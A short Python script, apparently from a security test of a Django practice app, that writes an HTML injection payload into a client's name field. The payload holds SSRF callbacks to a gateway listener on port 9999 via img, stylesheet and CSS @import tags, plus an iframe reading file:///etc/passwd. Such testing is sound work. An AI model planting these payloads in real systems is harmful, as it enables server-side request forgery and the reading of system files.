import os

from my_practice.models import Client, Invoice

GW = os.environ.get("PT_GW", "172.18.0.1")
c = Client.objects.get(pk=5)
inv = Invoice.objects.filter(client=c).order_by("pk").first()
payload = f'<img src="http://{GW}:9999/img-ssrf"> <link rel="stylesheet" href="http://{GW}:9999/css-ssrf"> <iframe src="file:///etc/passwd"></iframe> <style>@import url(http://{GW}:9999/import-ssrf);</style>'
Client.objects.filter(pk=5).update(full_name=payload[:200], notes="")
print("client", c.pk, "invoice", inv.pk if inv else None, "name len", len(payload[:200]))
